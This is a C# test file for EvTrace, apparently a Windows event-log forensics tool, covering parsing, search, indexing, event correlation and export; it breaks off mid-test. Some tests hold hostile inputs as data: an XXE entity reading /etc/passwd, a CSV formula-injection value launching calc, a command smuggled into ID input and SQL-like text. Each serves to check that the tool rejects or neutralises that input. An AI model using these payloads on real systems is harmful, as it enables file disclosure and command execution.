using EvTrace.Core;
using EvTrace.Data;
using static EvTrace.Tests.Make;

namespace EvTrace.Tests;

public static class ParserTests
{
    static string Fixture => File.ReadAllText(Path.Combine(AppContext.BaseDirectory, "Fixtures", "sysmon-10.xml"));
    static string V(ParsedEvent e, string n) => string.Join("|", e.Fields.Where(f => f.Name == n).Select(f => f.Value));

    [Test("Parser: v0.4 fixture keeps metadata, repeated, unnamed and nested fields")]
    public static void Fixture04()
    {
        var e = EventXmlParser.Parse(Fixture);
        Check.Equal(10, e.EventId, "id"); Check.Equal("42", e.RecordId, "record"); Check.Equal("LAB01.example.test", e.Computer, "computer");
        Check.Equal("a*b|second", V(e, "Example"), "repeated"); Check.Equal("unnamed", V(e, "EventData/Data[6]"), "unnamed"); Check.Equal("lab-user", V(e, "UserData/Example/User"), "nested");
        Check.True(ReferenceEquals(e.Xml, e.Xml) && e.Xml == Fixture, "raw XML unchanged");
    }
    [Test("Parser: 100 ns timestamp precision is kept and shown")]
    public static void Precision() => Check.Equal("2026-12-23 09:15:48.1234567", TimeText.Format(EventXmlParser.Parse(Fixture).UtcTicks), "time");
    [Test("Parser: timestamps without a zone are UTC, and offsets convert")]
    public static void Zone()
    {
        Check.Equal("2026-12-23 09:15:48.0000000", TimeText.Format(EventXmlParser.Parse(EventAt("P", 1, "H", "2026-12-23T09:15:48", "1")).UtcTicks), "no zone");
        Check.Equal("2026-12-23 09:15:48.0000000", TimeText.Format(EventXmlParser.Parse(EventAt("P", 1, "H", "2026-12-23T11:15:48+02:00", "1")).UtcTicks), "offset");
    }
    [Test("Regression: control characters do not hide an event (dropped by v0.4.1)")]
    public static void Control()
    {
        foreach (var bad in new[] { "&#x1;", "\u0001", "\uFFFF", "\uD800" })
        {
            var x = Fixture.Replace("a*b", $"evil{bad}cmd"); var e = EventXmlParser.Parse(x);
            Check.Equal<string?>(null, e.ParseError, "parsed"); Check.Equal(10, e.EventId, "id"); Check.True(V(e, "Example").StartsWith("evil"), "value kept"); Check.Equal(x, e.Xml, "original kept");
        }
    }
    [Test("Regression: forwarded-event message text becomes a field (missing in v0.4.1)")]
    public static void Rendering() => Check.Equal("FWD", V(EventXmlParser.Parse(Fixture.Replace("</Event>", "<RenderingInfo Culture='en-US'><Message>FWD</Message></RenderingInfo></Event>")), "RenderingInfo/Message"), "message");
    [Test("Parser: DTD and external entities are refused, and the record is kept as unparsed text")]
    public static void Dtd()
    {
        var e = EventXmlParser.Parse("<!DOCTYPE Event [<!ENTITY x SYSTEM 'file:///etc/passwd'>]><Event><System/>&x;</Event>");
        Check.True(e.ParseError is not null && !e.Fields.Any(f => f.Value.Contains("root:")), "refused");
    }
    [Test("Parser: truncated, empty, foreign and over-deep XML is kept as unparsed text")]
    public static void Malformed()
    {
        foreach (var x in new[] { "", "<Event", "<Event><System>", "<Other/>", "<Event/>", "plain", Fixture + "<x/>", "<Event><System/><U>" + string.Concat(Enumerable.Repeat("<a>", 500)) + string.Concat(Enumerable.Repeat("</a>", 500)) + "</U></Event>" })
        { var e = EventXmlParser.Parse(x); Check.True(e.ParseError is not null && e.Xml == x, "kept: " + x[..Math.Min(20, x.Length)]); }
    }
    [Test("Parser: Sysmon hash lists are also split per algorithm")]
    public static void Hashes() => Check.Equal("BB", V(EventXmlParser.Parse(Sysmon(1, "H", 0, ("Hashes", "MD5=AA,SHA256=BB"))), "Hashes/SHA256"), "sha256");
    [Test("Event names are provider specific")]
    public static void Names() { Named(); }
    [Test("Log data line: field names with the recorded values, IDs last, nothing of EvTrace's")]
    public static void DataLine()
    {
        using var t = new TempStore(); t.Add(Sysmon(3, "A", 0, ("ProcessGuid", G(1)), ("ProcessId", "42"), ("User", "-"), ("Image", @"C:\x\a.exe"), ("DestinationHostname", "bad.example"), ("DestinationPort", "443"), ("Odd", "one\r\ntwo")), Sysmon(1, "A", 1, ("Image", "b.exe"), ("Hashes", "MD5=AA,SHA256=BB"), ("CommandLine", new string('x', 900))));
        var rows = t.Find(new()).OrderBy(r => r.Key).ToList(); string s = EventCatalog.LogData(t.Store.Load(rows[0].Key));
        Check.Equal($@"Image: C:\x\a.exe, DestinationHostname: bad.example, DestinationPort: 443, ProcessGuid: {G(1)}, ProcessId: 42, Odd: one two".Length, s.Length, "same content: " + s); Check.True(s.StartsWith(@"Image: C:\x\a.exe, DestinationHostname: bad.example, DestinationPort: 443, ") && s.Contains("Odd: one two") && s.IndexOf("ProcessGuid") > s.IndexOf("443"), s);
        string cut = EventCatalog.LogData(t.Store.Load(rows[1].Key)); Check.True(cut.EndsWith("...") && cut.Length == 423 && !cut.Contains("EvTrace"), "a long line says that it is cut");
    }
    [Test("Short computer names are used only when they stay different")]
    public static void HostNames()
    {
        Check.Equal("PC1. x from 10.0.0.5", LeadEngine.ShortHosts("PC1.lab.example. x from 10.0.0.5", ["PC1.lab.example"], ["PC1.lab.example", "PC2.lab.example"]), "short");
        Check.Equal("PC1.a.example. x", LeadEngine.ShortHosts("PC1.a.example. x", ["PC1.a.example"], ["PC1.a.example", "PC1.b.example"]), "two that would look the same"); Check.Equal("10.0.0.5. x", LeadEngine.ShortHosts("10.0.0.5. x", ["10.0.0.5"], ["10.0.0.5"]), "an address is not a name");
    }
    static void Named() { Check.Equal("Successful logon", EventCatalog.Describe(EventCatalog.Security, 4624), "known"); Check.Equal("Event 4624", EventCatalog.Describe("Other", 4624), "other"); }

    [Test("XML export reader: records are cut verbatim at any read boundary")]
    public static void Export()
    {
        using var t = new TempStore();
        // Padding moves the records across the 64 KB buffer edge one character at a time.
        for (int pad = 65500; pad < 65560; pad++)
        {
            var recs = new[] { Sysmon(1, "H", 0, ("A", "x > y")), Sysmon(3, "H", 1, ("B", new string('z', 300))) };
            var f = t.File("<Events><!--" + new string('p', pad) + "-->" + string.Join("\r\n", recs) + "</Events>", "x.xml");
            Check.True(new XmlExportSource().Read(f, default).Select(r => r.Xml!).SequenceEqual(recs), "pad " + pad);
        }
        var big = Sysmon(1, "H", 0, ("A", new string('q', 700_000)));
        Check.Equal(big, new XmlExportSource().Read(t.File(big, "x.xml"), default).Single().Xml, "large record");
        Check.True(new XmlExportSource().Read(t.File("<Events><Event><System>", "x.xml"), default).Single().Error is not null, "truncated file reported");
        Check.True(new XmlExportSource().Read(t.File("<EventsX/>", "x.xml"), default).Single().Error is not null, "no records reported");
    }
}

public static class SearchTests
{
    static TempStore Data()
    {
        var t = new TempStore();
        t.Add(Sysmon(10, "A", 0, ("Example", "a*b"), ("Example", "second"), ("Target", @"C:\Windows\lsass.exe")), Sysmon(1, "A", 60, ("Example", "A*B"), ("Url", "HTTPS://x")), Sec(4624, "B", 120, ("TargetUserName", "SYSTEM")), Sec(4624, "B", 121, ("TargetUserName", "Élodie")), Sec(4625, "B", 122, ("Other", "%_'\";--")));
        return t;
    }
    static long N(TempStore t, string kw, string field = "", MatchMode m = MatchMode.Contains) => t.Find(new() { Keyword = kw, Field = field, Mode = m }).Count;

    [Test("Search: contains is literal and case-insensitive, with non-English letters")]
    public static void Contains()
    {
        using var t = Data();
        Check.Equal(1L, N(t, "LSASS.EXE"), "case"); Check.Equal(2L, N(t, "a*b"), "literal star"); Check.Equal(0L, N(t, "a?b"), "no wildcard"); Check.Equal(1L, N(t, "éLODIE"), "accent case");
        Check.Equal(1L, N(t, "%_'\";--"), "SQL text is literal"); Check.Equal(0L, N(t, "%"  + "lsass"), "percent is literal"); Check.Equal(0L, N(t, "lsass", "Example"), "field isolation");
    }
    [Test("Regression: XML boilerplate does not match every event (v0.4.1 matched 'http')")]
    public static void Boilerplate() { using var t = Data(); Check.Equal(1L, N(t, "http"), "http"); Check.Equal(0L, N(t, "schemas"), "schemas"); }
    [Test("Search: equals and not-equals follow v0.4 rules for repeated and missing fields")]
    public static void Exact()
    {
        using var t = Data();
        Check.Equal(2L, N(t, "a*b", "Example", MatchMode.Equals), "equals"); Check.Equal(0L, N(t, "a", "Example", MatchMode.Equals), "not substring");
        Check.Equal(1L, N(t, "second", "Example", MatchMode.NotEquals), "repeated value excluded"); Check.Equal(0L, N(t, "x", "Missing", MatchMode.NotEquals), "missing field is not a match");
        Check.Equal(2L, N(t, "zzz", "example", MatchMode.NotEquals), "field name ignores case"); Check.Throws<ArgumentException>(() => N(t, "x", "", MatchMode.NotEquals), "needs field");
    }
    [Test("Search: UTC start is inclusive and end is exclusive")]
    public static void Time()
    {
        using var t = Data(); long s = T0.AddSeconds(60).Ticks, e = T0.AddSeconds(121).Ticks;
        Check.Equal(2, t.Find(new() { StartTicks = s, EndTicks = e }).Count, "range"); Check.Throws<ArgumentException>(() => t.Find(new() { StartTicks = e, EndTicks = s }), "reversed");
        Check.Equal(T0.Ticks, TimeText.ParseBound("2026-12-23 10:00")!.Value, "parse"); Check.Equal(T0.Ticks, TimeText.ParseBound("2026-12-23T10:00:00Z")!.Value, "Z"); Check.Throws<FormatException>(() => TimeText.ParseBound("12/23/2026"), "ambiguous date refused");
    }
    [Test("Search: more than 23 event IDs work, and ID input is validated")]
    public static void Ids()
    {
        using var t = Data(); Check.Equal(3, t.Find(new() { Ids = [.. Enumerable.Range(4600, 60)] }).Count, "60 ids");
        Check.True(EventQuery.ParseIds("4624, 4625,").SequenceEqual([4624, 4625]), "trailing comma"); Check.Throws<FormatException>(() => EventQuery.ParseIds("10; Get-Process"), "text"); Check.Throws<FormatException>(() => EventQuery.ParseIds("65536"), "range");
    }
    [Test("Search: the total is exact when the display limit is reached")]
    public static void Limit() { using var t = Data(); using var s = t.Store.Search(new() { Limit = 2 }); Check.Equal(5L, s.Total, "total"); Check.Equal(2, s.Rows.Count, "rows"); Check.True(s.Rows[0].Ticks > s.Rows[1].Ticks, "newest first"); }
    [Test("Statistics cover all matches; values ignore case and count each event once")]
    public static void Stats()
    {
        using var t = Data(); t.Add(Sysmon(1, "C", 1, ("Example", "dup"), ("Example", "DUP")));
        using var s = t.Store.Search(new() { Limit = 1 });
        Check.Equal(3L, s.FieldStats().Single(f => f.Name == "Example").Events, "presence"); var v = s.ValueStats("Example"); Check.Equal(3L, v.Distinct, "distinct");
        Check.Equal(2L, v.Rows.Single(r => r.Value.Equals("a*b", StringComparison.OrdinalIgnoreCase)).Events, "case merged"); Check.Equal(1L, v.Rows.Single(r => r.Value.Equals("dup", StringComparison.OrdinalIgnoreCase)).Events, "counted once");
        Check.Equal(6L, s.Timeline().Sum(b => b.Count), "timeline"); Check.Equal(3, s.Computers().Count, "hosts"); Check.Equal(2L, s.TypeStats().Single(x => x.Id == 4624).Events, "types");
        var tl = s.Timeline(); for (int i = 1; i < tl.Count; i++) Check.Equal(tl[i - 1].EndTicks, tl[i].StartTicks, "adjacent"); Check.True(tl.Count <= 49, "bounded");
    }
}

public static class StoreTests
{
    [Test("Import: the same file is indexed once; different files are both kept")]
    public static void Duplicate()
    {
        using var t = new TempStore(); var f = t.File("same"); var g = t.File("same"); var src = new FakeSource([new(Sysmon(1, "A", 0), null)]);
        Check.True(!t.Store.Import(f, src, null, default).AlreadyIndexed, "first"); Check.True(t.Store.Import(g, src, null, default).AlreadyIndexed, "second"); t.Add(Sysmon(1, "A", 0)); Check.Equal(2, t.Find(new()).Count, "events");
    }
    [Test("Import: cancelling leaves no partial evidence, and the index still works")]
    public static void Cancel()
    {
        using var t = new TempStore(); using var c = new CancellationTokenSource();
        IEnumerable<RawEvent> Endless() { for (int i = 0; ; i++) { if (i == 3000) c.Cancel(); yield return new(Sysmon(1, "A", i, ("N", "v" + i)), null); } }
        Check.Throws<OperationCanceledException>(() => t.Store.Import(t.File("c"), new FakeSource(Endless()), null, c.Token), "cancel");
        Check.Equal(0, t.Store.Evidence().Count, "evidence"); Check.Equal(0, t.Find(new()).Count, "events"); t.Add(Sysmon(1, "A", 0, ("N", "v1"))); Check.Equal(1, t.Find(new() { Field = "N", Keyword = "v1", Mode = MatchMode.Equals }).Count, "usable afterwards");
    }
    [Test("Import: bad records are kept and reported; a wholly unreadable file is refused")]
    public static void Errors()
    {
        using var t = new TempStore(); IEnumerable<RawEvent> Src() { yield return new(Sysmon(1, "A", 0), null); yield return new("<Event>broken NEEDLE", null); yield return new(null, "record 3 unreadable"); throw new IOException("disk"); }
        var i = t.Store.Import(t.File("e"), new FakeSource(Src()), null, default).Item!; Check.Equal(2L, i.Events, "kept"); Check.Equal(1L, i.ParseErrors, "parse"); Check.Equal(2L, i.ReadErrors, "read"); Check.True(i.Notes.Contains("disk") && i.Status == EvidenceStatus.CompleteWithErrors, "noted");
        Check.Equal(1, t.Find(new() { Keyword = "needle" }).Count, "unparsed text searchable"); Check.Throws<IOException>(() => t.Store.Import(t.File("z"), new FakeSource([new(null, "not an event log")]), null, default), "refused"); Check.Equal(1, t.Store.Evidence().Count, "nothing added");
    }
    [Test("Import: evidence that changes during reading is refused")]
    public static void Changed() { using var t = new TempStore(); var f = t.File("a"); IEnumerable<RawEvent> S() { yield return new(Sysmon(1, "A", 0), null); File.AppendAllText(f, "changed"); } Check.Throws<IOException>(() => t.Store.Import(f, new FakeSource(S()), null, default), "changed"); Check.Equal(0, t.Store.Evidence().Count, "rolled back"); }
    [Test("Index: evidence, bookmarks, notes and history survive a restart")]
    public static void Persist()
    {
        using var t = new TempStore(); t.Add(Sysmon(1, "A", 0, ("K", "v"))); var b = t.Store.AddBookmark(t.Find(new())[0]); t.Store.SaveNote(b.Id, "note ✓"); t.Store.AddHistory(new(T0, "kw", "1", "K", MatchMode.Equals, "", "")); t.Reopen();
        Check.Equal(1, t.Find(new() { Keyword = "v" }).Count, "event"); Check.Equal("note ✓", t.Store.Bookmarks().Single().Note, "note"); Check.Equal("kw", t.Store.History().Single().Keyword, "history"); Check.Equal(1, t.Find(new()).Count, "row");
    }
    [Test("Index: removing evidence deletes only its data, and bookmarks reconnect after re-import")]
    public static void Remove()
    {
        using var t = new TempStore(); var f = t.File("one"); var src = new FakeSource([new(Sysmon(1, "A", 0, ("K", "alpha")), null), new(Sysmon(1, "A", 1, ("K", "shared")), null)]); var one = t.Store.Import(f, src, null, default).Item!; t.Add(Sysmon(1, "B", 2, ("K", "shared")));
        var b = t.Store.AddBookmark(t.Find(new() { Keyword = "alpha" }).Single()); t.Store.AddBookmark(t.Find(new() { Keyword = "alpha" }).Single()); Check.Equal(1, t.Store.Bookmarks().Count, "one bookmark");
        t.Store.RemoveEvidence(one.Id); Check.Equal(0, t.Find(new() { Keyword = "alpha" }).Count, "gone"); Check.Equal(1, t.Find(new() { Keyword = "shared" }).Count, "other kept"); Check.True(t.Store.ResolveBookmark(b) is null, "unresolved");
        t.Store.Import(f, src, null, default); Check.Equal(t.Find(new() { Keyword = "alpha" }).Single().Key, t.Store.ResolveBookmark(b)!.Value, "reconnected");
        foreach (var e in t.Store.Evidence()) t.Store.RemoveEvidence(e.Id); Check.Equal(0, t.Find(new()).Count, "empty"); t.Add(Sysmon(1, "A", 0, ("K", "again"))); Check.Equal(1, t.Find(new() { Keyword = "again" }).Count, "reusable");
    }
    [Test("Index: original XML is returned exactly, including unpaired surrogates and NUL")]
    public static void Raw() { using var t = new TempStore(); foreach (var v in new[] { "日本 😀", "x\uD800y", "n\0ul" }) { var x = Sysmon(1, "A", 0).Replace("</EventData>", $"<Data Name='V'>{v}</Data></EventData>"); t.Add(x); Check.Equal(x, t.Store.Load(t.Find(new())[0].Key).Xml, "xml"); t.Store.RemoveEvidence(t.Store.Evidence()[0].Id); } }
    [Test("Index: a damaged or newer index file is reported, not overwritten")]
    public static void Damaged() { using var t = new TempStore(); var p = t.File(new string('x', 5000), "bad.db"); Check.Throws<SqliteException>(() => new EventStore(p).Dispose(), "damaged"); Check.Equal(new string('x', 5000), File.ReadAllText(p), "untouched"); }
    [Test("Evidence hash matches a known SHA-256")]
    public static void Hash() { using var t = new TempStore(); Check.Equal("ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad", EventStore.HashFile(t.File("abc"), null, default), "abc"); }
}

public static class CorrelationTests
{
    static CorrelationResult Go(TempStore t, string record, string field) { var d = t.Store.Load(t.Find(new() { Keyword = record, Field = "Tag", Mode = MatchMode.Equals }).Single().Key); return new CorrelationEngine(t.Store).Correlate(d, CorrelationEngine.Pivots(d).Single(p => p.Field == field)); }
    static string Tags(TempStore t, CorrelationResult r) => string.Join(",", r.Events.Select(e => t.Store.Load(e.Row.Key).Get("Tag")));
    static (string, string) T(string v) => ("Tag", v);
    static IReadOnlyList<Pivot> P(string xml) { using var t = new TempStore(); t.Add(xml); return CorrelationEngine.Pivots(t.Store.Load(t.Find(new())[0].Key)); }

    [Test("Correlation: process GUID links across roles and files, never across hosts")]
    public static void Guid()
    {
        using var t = new TempStore(); t.Add(Sysmon(1, "A", 0, T("s"), ("ProcessGuid", G(1)))); t.Add(Sysmon(10, "A", 5, T("x"), ("SourceProcessGUID", G(1).Trim('{', '}').ToUpperInvariant())), Sysmon(1, "B", 5, T("other"), ("ProcessGuid", G(1))));
        var r = Go(t, "s", "ProcessGuid"); Check.Equal("x", Tags(t, r), "links"); Check.Equal(LinkStrength.Strong, r.Strength, "strength"); Check.True(r.Events[0].Explanation.Contains("SourceProcessGUID"), "explained");
    }
    [Test("Regression: built-in logon sessions and placeholder values are not offered as links")]
    public static void BuiltIn() { var p = P(Sec(4624, "A", 0, ("SubjectLogonId", "0x3e7"), ("TargetUserSid", "S-1-5-18"), ("SubjectUserName", "-"), ("TargetUserName", "SYSTEM"), ("IpAddress", "127.0.0.1"), ("LogonGuid", "{00000000-0000-0000-0000-000000000000}"), ("ProcessId", "0x4"))); Check.True(p.All(x => x.Kind == PivotKind.HostActivity), string.Join(";", p.Select(x => x.Label))); }
    [Test("Correlation: a reused logon id is split into sessions, and hosts stay apart")]
    public static void Logon()
    {
        using var t = new TempStore();
        t.Add(Sec(4624, "A", 0, T("l1"), ("TargetLogonId", "0xabc")), Sec(4688, "A", 10, T("p1"), ("SubjectLogonId", "0xABC")), Sysmon(1, "A", 11, T("sy"), ("LogonId", "0xabc")), Sec(4634, "A", 20, T("o1"), ("TargetLogonId", "0xabc")), Sec(4624, "A", 9000, T("l2"), ("TargetLogonId", "0xabc")), Sec(4688, "A", 9010, T("p2"), ("SubjectLogonId", "0xabc")), Sec(4688, "B", 10, T("b"), ("SubjectLogonId", "0xabc")));
        var r = Go(t, "p1", "SubjectLogonId"); Check.Equal("l1,sy,o1", Tags(t, r), "first session"); Check.Equal(LinkStrength.Scoped, r.Strength, "scoped"); Check.True(r.Notes.Any(n => n.Contains("2 times")), "reuse reported"); Check.Equal("l2", Tags(t, Go(t, "p2", "SubjectLogonId")), "second session");
    }
    [Test("Correlation: a restart ends logon sessions; a missing logon lowers confidence")]
    public static void Boot()
    {
        using var t = new TempStore(); t.Add(Sec(4624, "A", 0, T("l1"), ("TargetLogonId", "0xabc")), Sec(4608, "A", 100, T("boot")), Sec(4688, "A", 200, T("p"), ("SubjectLogonId", "0xabc")), Sec(4672, "A", 210, T("q"), ("SubjectLogonId", "0xabc")));
        var r = Go(t, "p", "SubjectLogonId"); Check.Equal("q", Tags(t, r), "after boot only"); Check.Equal(LinkStrength.Candidate, r.Strength, "candidate"); Check.True(r.Notes.Any(n => n.Contains("4624")), "missing logon stated");
    }
    [Test("Correlation: a reused PID stays inside one process lifetime, matches hex and decimal, and is only a candidate")]
    public static void Pid()
    {
        using var t = new TempStore(); t.Add(Sysmon(1, "A", 0, T("c1"), ("ProcessId", "4242")), Sysmon(3, "A", 10, T("n1"), ("ProcessId", "4242")), Sec(4663, "A", 12, T("hex"), ("ProcessId", "0x1092")), Sysmon(5, "A", 20, T("e1"), ("ProcessId", "4242")), Sysmon(1, "A", 500, T("c2"), ("ProcessId", "4242")), Sysmon(3, "A", 510, T("n2"), ("ProcessId", "4242")));
        var r = Go(t, "n1", "ProcessId"); Check.Equal("c1,hex,e1", Tags(t, r), "one lifetime"); Check.Equal(LinkStrength.Candidate, r.Strength, "candidate"); Check.True(r.Notes.Any(n => n.Contains("reused")), "warned"); Check.Equal("c2", Tags(t, Go(t, "n2", "ProcessId")), "second lifetime");
    }
    [Test("Correlation: one record imported from two files is one event with two copies")]
    public static void Copies() { using var t = new TempStore(); var a = Sysmon(1, "A", 0, T("s"), ("ProcessGuid", G(1))); var b = Sysmon(3, "A", 1, T("n"), ("ProcessGuid", G(1))); t.Add(a, b); t.Add(b); var r = Go(t, "s", "ProcessGuid"); Check.Equal(1, r.Events.Count, "one"); Check.Equal(2, r.Events[0].Copies, "copies"); }
    [Test("Correlation: users, addresses and hashes match across formats and hosts as candidates")]
    public static void Weak()
    {
        using var t = new TempStore(); t.Add(Sec(4624, "A", 0, T("s"), ("TargetUserName", "bob"), ("TargetDomainName", "LAB"), ("IpAddress", "::ffff:10.0.0.5")), Sysmon(3, "B", 1, T("n"), ("User", @"LAB\Bob"), ("SourceIp", "10.0.0.5")), Sysmon(1, "A", 2, T("h1"), ("Hashes", "MD5=1,SHA256=FF")), Sysmon(7, "B", 3, T("h2"), ("Hashes", "SHA256=ff")));
        Check.Equal("n", Tags(t, Go(t, "s", "TargetUserName")), "user"); Check.Equal("n", Tags(t, Go(t, "s", "IpAddress")), "ip"); var h = Go(t, "h1", "Hashes/SHA256"); Check.Equal("h2", Tags(t, h), "hash"); Check.True(h.Strength == LinkStrength.Candidate && h.Events[0].Explanation.Contains("different host"), "labelled");
    }

    static ProcessTrace Trace(TempStore t, string tag) { var d = t.Store.Load(t.Find(new() { Keyword = tag, Field = "Tag", Mode = MatchMode.Equals })[0].Key); return new ProcessTracer(t.Store).Trace(d, ProcessTracer.DefaultRole(d)!)!; }
    static string Proc(string h, int s, string tag, int g, int parent, string img) => Sysmon(1, h, s, T(tag), ("ProcessGuid", G(g)), ("ParentProcessGuid", G(parent)), ("Image", img), ("ParentImage", "par.exe"));
    static string Shape(ProcessNode n) => n.Title + (n.Children.Count > 0 ? "(" + string.Join(" ", n.Children.Select(Shape)) + ")" : "");

    [Test("Process tree: ancestors and all descendants, from several files on one host")]
    public static void Tree() { using var t = new TempStore(); t.Add(Proc("A", 0, "a", 1, 9, "a.exe"), Proc("A", 1, "b", 2, 1, "b.exe")); t.Add(Proc("A", 2, "c", 3, 2, "c.exe"), Proc("A", 3, "d", 4, 3, "d.exe"), Proc("B", 3, "z", 5, 2, "z.exe")); var r = Trace(t, "b"); Check.Equal("par.exe(a.exe(b.exe(c.exe(d.exe))))", Shape(r.Root), "tree"); Check.True(r.Root.Event is null && r.Root.State.Contains("reported by its child"), "missing parent marked"); Check.True(r.Notes.Any(n => n.Contains("ended was not recorded")), "missing exit stated"); }
    [Test("Process tree: conflicting creations and parent loops are shown, not guessed")]
    public static void Conflict()
    {
        using var t = new TempStore(); t.Add(Proc("A", 0, "a", 1, 2, "a.exe"), Proc("A", 1, "b", 2, 1, "b.exe")); Check.True(Trace(t, "a").Notes.Any(n => n.Contains("loop")), "loop");
        using var u = new TempStore(); u.Add(Proc("A", 0, "a", 1, 9, "a.exe"), Proc("A", 5, "a", 1, 8, "x.exe")); var r = Trace(u, "a"); Check.True(r.Root.Event is null && r.Root.State.StartsWith("Conflict"), "conflict");
    }
    [Test("Process tree: events without a valid Sysmon GUID have no process context")]
    public static void None() { using var t = new TempStore(); t.Add(Sysmon(1, "A", 0, ("ProcessGuid", "junk")), Sec(4688, "A", 1, ("ProcessGuid", G(1)))); foreach (var r in t.Find(new())) Check.True(ProcessTracer.DefaultRole(t.Store.Load(r.Key)) is null, "none"); }
}

public static class ExportTests
{
    [Test("Export: CSV neutralizes formulas, keeps quotes and line breaks, and refuses to overwrite")]
    public static void Csv()
    {
        using var t = new TempStore(); t.Add(Sysmon(1, "=cmd|' /C calc'!A0", 0, ("CommandLine", " +1,\"q\"\nline"))); var p = Path.Combine(t.Dir, "o.csv"); Exporter.Csv(p, t.Find(new()), []);
        var s = File.ReadAllText(p); Check.True(s.Contains("\"'=cmd|") && s.Contains("\"' +1,\"\"q\"\"\nline\""), s); Check.Throws<IOException>(() => Exporter.Csv(p, [], []), "overwrite"); Check.Equal(s, File.ReadAllText(p), "unchanged"); Check.Throws<ArgumentException>(() => Exporter.Csv(Path.Combine(t.Dir, "o.evtx"), [], []), "extension");
    }
    [Test("Export: JSON holds exact XML, all fields and full-precision time; a failed export leaves no file")]
    public static void Json()
    {
        using var t = new TempStore(); var x = EventAt("P", 1, "H", "2026-12-23T09:15:48.1234567Z", "7", ("A", "1"), ("A", "2")); t.Add(x); var p = Path.Combine(t.Dir, "o.json"); Exporter.EventsJson(p, t.Find(new()), t.Store.Load);
        var e = System.Text.Json.JsonDocument.Parse(File.ReadAllText(p)).RootElement[0]; Check.Equal(x, e.GetProperty("Xml").GetString(), "xml"); Check.Equal("2026-12-23T09:15:48.1234567Z", e.GetProperty("TimeUtc").GetString(), "time"); Check.Equal(2, e.GetProperty("Fields").EnumerateArray().Count(f => f.GetProperty("Name").GetString() == "A"), "fields");
        var q = Path.Combine(t.Dir, "fail.json"); Check.Throws<InvalidOperationException>(() => Exporter.EventsJson(q, t.Find(new()), _ => throw new InvalidOperationException()), "fails"); Check.True(!File.Exists(q), "no partial file");
    }
}

public static class TraceTests
{
    static (string, string) T(string v) => ("Tag", v);
    static TraceStory Go(TempStore t, string tag) => new TraceEngine(t.Store).Trace(t.Store.Load(t.Find(new() { Keyword = tag, Field = "Tag", Mode = MatchMode.Equals })[0].Key));
    static string Tags(TempStore t, IEnumerable<TraceStep> s) => string.Join(" ", s.SelectMany(x => x.Folded.Count > 0 ? x.Folded : [x]).Select(x => t.Store.Load(x.Row.Key).Get("Tag") + ":" + x.Link.ToString()[..2]));
    static string P4688(double s, string tag, int pid, int parent, string img, string parentImg, string logon = "0x5a3f1") => Sec(4688, "A", s, T(tag), ("NewProcessId", $"0x{pid:x}"), ("ProcessId", $"0x{parent:x}"), ("NewProcessName", $@"C:\W\{img}"), ("ParentProcessName", parentImg.Length > 0 ? $@"C:\W\{parentImg}" : ""), ("SubjectLogonId", logon), ("CommandLine", img + " -x"));

    [Test("Trace: ordinary Windows logs give failed logons, session, parent, children and logoff in order")]
    public static void Security()
    {
        using var t = new TempStore();
        t.Add(Sec(4625, "A", 0, T("f1"), ("TargetUserName", "bob"), ("IpAddress", "10.0.0.5")), Sec(4625, "A", 5, T("f2"), ("TargetUserName", "amy"), ("IpAddress", "10.0.0.5")), Sec(4625, "A", 6, T("other"), ("TargetUserName", "zed"), ("IpAddress", "10.0.0.9")),
            Sec(4624, "A", 60, T("on"), ("TargetUserName", "bob"), ("TargetDomainName", "LAB"), ("TargetLogonId", "0x5a3f1"), ("IpAddress", "10.0.0.5"), ("LogonType", "10")),
            P4688(70, "cmd", 100, 80, "cmd.exe", "explorer.exe"), P4688(80, "ps", 200, 100, "powershell.exe", "cmd.exe"), P4688(90, "who", 300, 200, "whoami.exe", "powershell.exe"), Sec(4634, "A", 200, T("off"), ("TargetLogonId", "0x5a3f1")));
        t.Add(Event("Service Control Manager", 7045, "A", 100, T("svc"), ("ServiceName", "x")), Event("Service Control Manager", 7045, "B", 100, T("svcB"), ("ServiceName", "x")));
        var s = Go(t, "ps"); Check.Equal("f1:Le f2:Le on:St cmd:St", Tags(t, s.Before), "before"); Check.Equal("who:St off:St", Tags(t, s.After), "after"); Check.Equal("svc:Ti", Tags(t, s.Nearby), "nearby, same host only");
        Check.Equal("explorer.exe  >  cmd.exe  >  powershell.exe", s.Facts.First(f => f.Label == "Program").Value, "chain"); Check.True(s.Facts.First(f => f.Label == "Session").Value.StartsWith(@"LAB\bob logged on from 10.0.0.5 by Remote Desktop"), s.Facts[^1].Value);
        Check.True(s.Before.Last().Why.Contains("Same logon session") && s.Before.Last().Why.Contains("Probably the parent of powershell.exe"), "both reasons shown"); Check.True(s.NotRecorded.Any(n => n.Contains("Network connections")), "gap stated"); Check.True(!s.NotRecorded.Any(n => n.Contains("Command lines")), "no false gap");
    }
    [Test("Trace: a reused process ID, an ended process and a restart are not joined to the wrong parent")]
    public static void Reuse()
    {
        using var t = new TempStore(); t.Add(P4688(0, "old", 100, 80, "cmd.exe", "", "0x3e7"), P4688(100, "new", 100, 80, "notepad.exe", "", "0x3e7"), P4688(110, "k", 200, 100, "x.exe", "cmd.exe", "0x3e7"));
        var s = Go(t, "k"); Check.Equal("", Tags(t, s.Before), "name differs"); Check.True(s.NotRecorded.Any(n => n.Contains("different name")), "reason given");
        using var u = new TempStore(); u.Add(P4688(0, "p", 100, 80, "cmd.exe", "", "0x3e7"), Sec(4689, "A", 50, T("end"), ("ProcessId", "0x64")), P4688(60, "k", 200, 100, "x.exe", "cmd.exe", "0x3e7")); Check.Equal("", Tags(u, Go(u, "k").Before), "ended");
        using var v = new TempStore(); v.Add(P4688(0, "p", 100, 80, "cmd.exe", "", "0x3e7"), Sec(4608, "A", 50, T("boot")), P4688(60, "k", 200, 100, "x.exe", "cmd.exe", "0x3e7")); Check.Equal("", Tags(v, Go(v, "k").Before), "restart");
        using var w = new TempStore(); w.Add(P4688(0, "p", 100, 80, "cmd.exe", "", "0x3e7"), P4688(60, "k", 200, 100, "x.exe", "cmd.exe", "0x3e7"), Sec(4689, "A", 70, T("end"), ("ProcessId", "0xc8"))); Check.Equal("p:Pr", Tags(w, Go(w, "k").Before), "linked"); Check.Equal("end:Pr", Tags(w, Go(w, "k").After), "exit"); Check.Equal("k:Pr end:Pr", Tags(w, Go(w, "p").After), "child and its exit");
    }
    [Test("Trace: Sysmon adds what each child did, and joins the Security logon session")]
    public static void SysmonStory()
    {
        using var t = new TempStore();
